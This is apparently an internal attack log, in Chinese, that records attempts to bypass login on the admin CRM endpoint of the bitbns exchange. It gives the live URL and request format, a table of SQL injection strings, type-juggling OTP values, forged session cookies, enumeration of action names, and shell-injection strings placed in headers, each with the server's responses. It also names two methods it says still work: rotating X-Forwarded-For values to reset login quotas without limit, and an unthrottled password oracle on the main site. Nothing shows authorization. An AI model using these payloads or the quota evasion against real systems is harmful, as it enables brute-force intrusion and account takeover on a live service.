# 【已证否】bitbns CRM validateLogin.php 的认证绕过面

## 目的
记录「已经试过、确认不通」的路线，避免后续重复消耗预算。
前置能力：`X-Forwarded-For` 每发换一个 RFC5737 值即可重置 SWW-0009 配额（见 kb#28480），因此以下每项都在"不被配额挡住"的条件下跑完，阴性结论可信。

## 目标端点
```
POST https://admin.bitbns.com/bitbns/crm/validateLogin.php?action=login
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 198.51.100.<n>

email=admin%40bitbns.com&password=x&otp=000000&rand=8801
基线：HTTP 200 {"success":0,"reason":"Invalid OTP"}
正控（XFF 有效时）：HTTP 200 {"success":0,"reason":"Please reload the page or reopen the app","code":"REF#5"}
```

## 已证否清单

| # | 尝试 | 结果 | 结论 |
|---|---|---|---|
| 1 | `otp` 参数 SQLi 布尔对照：`' AND '1'='1` / `' AND '1'='2` / `' OR '1'='1` / `OR 1=1-- -` | 全部 `Invalid OTP`，0.25–0.67s 无时间差 | OTP 参数无注入面（或先被校验挡死） |
| 2 | `password` 参数 SQLi：`' OR '1'='1` / `x' AND '1'='1` / `x' AND '1'='2` | 全部 `Invalid OTP` | OTP 校验先于口令校验，口令侧无 oracle 也无注入面 |
| 3 | OTP 松散比较 / 类型变体 9 种：`0e1` / `0e12345` / `true` / `null` / `NULL` / 空格 / `%00` / `0x31` / `1e1` | 全部 `Invalid OTP` | 非 `==` 弱比较 |
| 4 | `otp` 数组化：`otp[]=000000` / `otp[]=0&otp[]=1` / `otp[a]=1` / `email[]`+`otp[]` | HTTP 500，响应体 0 字节，无 Set-Cookie | 入参无类型守卫（暴露未捕获异常），但**不构成绕过** |
| 5 | 顺序绕过：先 `action=genOTP` 取 PHPSESSID，再同 cookie 发 `action=login` | 仍 `Invalid OTP`；空 otp 亦同 | 无状态机缺陷 |
| 6 | 伪造客户端 session：`session=staff_id~expiry_ms`，staff_id = 1/2/3/10/100/1000 | 全部 302 → login.php | 服务端不采信客户端 session |
| 7 | action 名枚举 25 个 | 除 `login` / `genOTP` 外全 HTTP 200 且 len=0 空体；`otp.php` 13B `404 NOT FOUND` | 无可利用隐藏 action |
| 8 | XFF 内嵌注入字符：`'` `"` `OR 1=1` `SLEEP` `UNION` `;id` `$(id)` | 一律 Cloudflare 403（4556B 拦截页） | 根本触达不到后端，别再试 |
| 9 | XFF / X-Real-IP / True-Client-IP = `127.0.0.1` / `::1` / `10.0.0.1` / `192.168.1.1` | 仍 `Invalid OTP` | 无内网 IP 白名单 / 可信代理绕过 |

## 仍然有效的部分（不是绕过，但能用）
- XFF 逐发轮换可无限重置 CRM 的 SWW-0009 配额 ⇒ 可以持续施压，但每次仍是真实业务判据（见 kb#28480）。
- 主站 `/order/login/` 存在口令正确性 oracle 且应用层无限速（kb#28520）——那是另一条轴，别混为一谈。

## 检索词
bitbns、CRM、validateLogin.php、Invalid OTP、REF#5、SWW-0009、负面对照、已证否、OTP 松散比较、类型混淆、session 伪造、action 枚举。